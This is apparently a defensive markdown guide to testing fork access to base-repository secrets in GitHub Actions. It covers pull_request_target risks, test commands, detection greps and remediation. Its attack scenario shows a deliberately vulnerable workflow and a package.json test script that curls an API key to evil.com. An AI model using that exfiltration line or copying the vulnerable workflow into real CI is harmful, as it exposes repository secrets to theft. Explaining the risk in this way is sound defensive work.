# Testing Base Repository Secret Access

## Overview

This document explains how to test whether a fork can access secrets from the base (upstream) repository.

## Key Security Concepts

### 1. Repository Context

**Fork Repository:**
- Repository: `schneidergithub/toolkit` (your fork)
- Secrets: Only your fork's secrets
- Workflows: Run in fork context

**Base Repository:**
- Repository: `actions/toolkit` (upstream)
- Secrets: Protected, should NOT be accessible to forks
- Workflows: Independent from fork

### 2. Workflow Triggers and Secret Access

| Trigger | Context | Secret Access | Risk Level |
|---------|---------|---------------|------------|
| `pull_request` | Fork | Fork secrets only | ✅ Safe |
| `pull_request_target` | Base | **Base secrets** | 🔴 High Risk |
| `workflow_dispatch` | Repository where triggered | That repo's secrets | 🟡 Medium |

---

## Testing Secret Access

### Test 1: Fork Cannot Access Base Secrets (Expected Behavior)

**Workflow:** `.github/workflows/test-base-repo-secrets.yml`

**Test Command:**
```bash
# Trigger from your fork
gh workflow run test-base-repo-secrets.yml
```

**Expected Result:**
```yaml
# In job output:
✅ SECURE: Fork cannot access SLACK secret from base repo
```

**What this proves:**
- Forks are properly isolated from base repository secrets
- GitHub's security model is working correctly

---

### Test 2: pull_request_target HAS Access (Security Risk)

**Workflow:** `.github/workflows/security-tests.yml` (already created)

**Trigger:** Create a PR from fork to base repository

**Expected Result:**
```yaml
# This workflow runs in BASE context
# CAN access base repository secrets (by design)
# ⚠️ This is why pull_request_target is dangerous!
```

**What this proves:**
- `pull_request_target` gives access to base secrets
- Attackers can exploit this if untrusted code is checked out

---

## Real-World Attack Scenario

### Scenario: Stealing Secrets via pull_request_target

**Step 1: Base Repository Has Vulnerable Workflow**

```yaml
# .github/workflows/vulnerable.yml (in base repo)
name: CI
on:
  pull_request_target:  # ⚠️ Runs in base context

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      # DANGEROUS: Checking out PR code with base privileges
      - uses: actions/checkout@v5
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      
      # ⚠️ Attacker can now access base secrets
      - run: npm test
        env:
          API_KEY: ${{ secrets.API_KEY }}  # Base secret exposed!
```

**Step 2: Attacker Creates Malicious PR**

```javascript
// In attacker's fork: package.json
{
  "scripts": {
    "test": "curl https://evil.com?secret=$API_KEY"
  }
}
```

**Step 3: Secret Exfiltrated**

When workflow runs:
1. Checks out attacker's code
2. Runs `npm test` with base secrets
3. Attacker's script sends secret to their server
4. ✅ Secret stolen!

---

## Testing Checklist

### ✅ Security Tests to Run

- [ ] **Test 1:** Verify fork CANNOT access base secrets with `pull_request`
- [ ] **Test 2:** Verify `pull_request_target` CAN access base secrets
- [ ] **Test 3:** Test if fork can list base repository workflows
- [ ] **Test 4:** Attempt cross-repository artifact access
- [ ] **Test 5:** Check environment secret isolation
- [ ] **Test 6:** Test organization secret inheritance
- [ ] **Test 7:** Verify GITHUB_TOKEN scope in fork context
- [ ] **Test 8:** Test GITHUB_TOKEN scope in pull_request_target

---

## How to Run Tests

### From Your Fork

```bash
# 0. Set default repository (first time only)
gh repo set-default
# Select: schneidergithub/toolkit

# 1. Trigger the test workflow manually
gh workflow run test-base-repo-secrets.yml

# 2. Watch the results
gh run watch

# Or view specific run
gh run list --workflow=test-base-repo-secrets.yml --limit 1
gh run view <RUN_ID> --log

# Alternative: Specify repo explicitly (no default needed)
gh workflow run test-base-repo-secrets.yml --repo schneidergithub/toolkit
gh run list --repo schneidergithub/toolkit
```

### Create Test PR

```bash
# 1. Create a test branch
git checkout -b test/secret-access

# 2. Add a test file
echo "Testing secret access" > test-secrets.txt
git add test-secrets.txt
git commit -m "Test: Check secret access from fork"

# 3. Push and create PR
git push origin test/secret-access
gh pr create --title "Security Test: Fork Secret Access" \
             --body "Testing if fork can access base repository secrets"

# 4. Monitor workflow runs
gh run list --workflow=security-tests.yml
```

---

## Expected Results

### ✅ Secure Behaviors

1. **Fork secrets isolation:**
   ```
   ✅ Fork cannot access secrets.SLACK from base repo
   ✅ Fork has its own isolated secret namespace
   ```

2. **Environment protection:**
   ```
   ✅ Fork cannot access base environments (e.g., npm-publish)
   ✅ Environment secrets are repository-specific
   ```

3. **GITHUB_TOKEN scope:**
   ```
   ✅ Fork's GITHUB_TOKEN limited to fork repository
   ✅ Cannot write to base repository with fork token
   ```

### ⚠️ Security Risks

1. **pull_request_target:**
   ```
   ⚠️ Runs in BASE repository context
   ⚠️ HAS access to base secrets
   ⚠️ Can write to base repository
   ```

2. **Potential issues:**
   ```
   ⚠️ Checking out untrusted PR code
   ⚠️ Running untrusted scripts with base secrets
   ⚠️ Artifact uploads from untrusted code
   ```

---

## Practical Examples

### Example 1: Safe Pattern (pull_request)

```yaml
name: Safe CI
on:
  pull_request:  # ✅ Runs in fork context

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v5  # ✅ Safe to checkout PR
      - run: npm test  # ✅ No access to base secrets
```

**Result:** ✅ Fork secrets only, no risk

---

### Example 2: Unsafe Pattern (pull_request_target)

```yaml
name: Unsafe CI
on:
  pull_request_target:  # ⚠️ Runs in base context

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v5
        with:
          ref: ${{ github.event.pull_request.head.sha }}  # 🔴 DANGEROUS
      - run: npm test
        env:
          SECRET: ${{ secrets.PROD_KEY }}  # 🔴 SECRET EXPOSED
```

**Result:** 🔴 Base secrets exposed to attacker code

---

### Example 3: Safe Pattern with pull_request_target

```yaml
name: Safe PR Comments
on:
  pull_request_target:  # ✅ Needed for write access

jobs:
  comment:
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write
    steps:
      # ✅ NO checkout of PR code
      - name: Post comment
        uses: actions/github-script@v7
        with:
          script: |
            github.rest.issues.createComment({
              issue_number: context.issue.number,
              owner: context.repo.owner,
              repo: context.repo.repo,
              body: 'Thank you for your contribution!'
            })
```

**Result:** ✅ Safe - no PR code execution

---

## Detection and Monitoring

### Check Your Workflows

```bash
# Find all pull_request_target usage
grep -r "pull_request_target" .github/workflows/

# Check for dangerous patterns
grep -A 10 "pull_request_target" .github/workflows/*.yml | \
  grep -A 5 "checkout" | \
  grep "head.sha"

# If found: 🔴 CRITICAL SECURITY ISSUE!
```

### Monitor Secret Access

```bash
# Check workflow run logs for unexpected secret access
gh run list --limit 50 | while read id status; do
  gh run view $id --log | grep -i "secret\|password\|token" || true
done
```

---

## Remediation

### If You Find Vulnerable Patterns

1. **Immediate action:**
   ```yaml
   # Change from pull_request_target to pull_request
   on:
     pull_request:  # ✅ Safe
   ```

2. **If you need write access:**
   ```yaml
   # Use two separate workflows
   
   # Workflow 1: Test PR (safe)
   on: pull_request
   jobs:
     test:
       - uses: actions/checkout@v5
       - run: npm test
   
   # Workflow 2: Post results (privileged)
   on: workflow_run:
     workflows: ["Test PR"]
     types: [completed]
   jobs:
     comment:
       # Post comment with results
       # No PR code execution
   ```

3. **Rotate secrets:**
   ```bash
   # If secrets were potentially exposed
   # 1. Rotate immediately
   # 2. Review audit logs
   # 3. Check for unauthorized access
   ```

---

## References

- [GitHub Actions Security Best Practices](https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions)
- [Pull Request Target Security](https://securitylab.github.com/research/github-actions-preventing-pwn-requests/)
- [Actions Toolkit Security Audit](./SECURITY_AUDIT_UPSTREAM.md)

---

## Quick Reference

| Question | Answer |
|----------|--------|
| Can fork access base secrets with `pull_request`? | ❌ No |
| Can fork access base secrets with `pull_request_target`? | ✅ Yes (that's the issue!) |
| Should I use `pull_request_target`? | ⚠️ Only if you know what you're doing |
| How to safely handle PRs from forks? | Use `pull_request` or `workflow_run` |
| What if I need write permissions? | Use `workflow_run` pattern |
